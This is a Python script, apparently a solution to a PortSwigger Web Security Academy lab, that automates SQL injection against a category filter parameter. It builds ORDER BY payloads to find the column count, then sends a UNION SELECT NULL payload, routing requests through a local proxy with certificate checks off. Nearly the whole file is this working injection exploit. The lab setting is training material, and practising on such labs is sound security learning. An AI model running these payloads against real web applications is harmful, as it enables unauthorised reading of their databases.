import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080"
}


def find_columns(url, category, cookies=None):
    target_url = url.rstrip("/") + "/filter"

    for n in range(1, 20):
        payload = f"{category}' order by {n}-- -"
        print("[*]payload:", payload)
        params = {"category": payload}

        r = requests.get(
            target_url,
            params=params,
            verify=False,
            timeout=20,
            proxies=proxies,
            cookies=cookies
        )

        print(f"[*] order by {n} 状态码:", r.status_code)

        if r.status_code != 200 or "Internal Server Error" in r.text:
            return n - 1

    return None


def union_solve(url, category, cols, cookies=None):
    target_url = url.rstrip("/") + "/filter"
    nulls = ",".join(["null"] * cols)
    payload = f"{category}' union select {nulls}-- -"
    print("[*]union payload:", payload)
    params = {"category": payload}

    r = requests.get(
        target_url,
        params=params,
        verify=False,
        timeout=20,
        proxies=proxies,
        cookies=cookies
    )

    print("[*] union 状态码:", r.status_code)
    print("[*] 包含 solved 标记:", "widgetcontainer-lab-status is-solved" in r.text)

    if r.status_code == 200 and "Internal Server Error" not in r.text:
        return True
    return False


if __name__ == "__main__":
    try:
        base_url = sys.argv[1]
        category = sys.argv[2]
        session = sys.argv[3] if len(sys.argv) > 3 else None
    except IndexError:
        print(f"[-]Usage:{sys.argv[0]} <url> <category> [session]")
        print(f"[-]Example:{sys.argv[0]} https://xxxx.web-security-academy.net Pets")
        print(f"[-]Example:{sys.argv[0]} https://xxxx.web-security-academy.net Pets 你的session值")
        sys.exit(1)

    cookies = {"session": session} if session else None

    cols = find_columns(base_url, category, cookies)

    if cols:
        print(f"[+]查询返回列数:{cols}")

        if union_solve(base_url, category, cols, cookies):
            print("[+] UNION SELECT 成功，实验已 Solved。")
        else:
            print("[-] UNION SELECT 失败。")
    else:
        print("[-]未测出列数。")
        print("[-]未测出列数。")
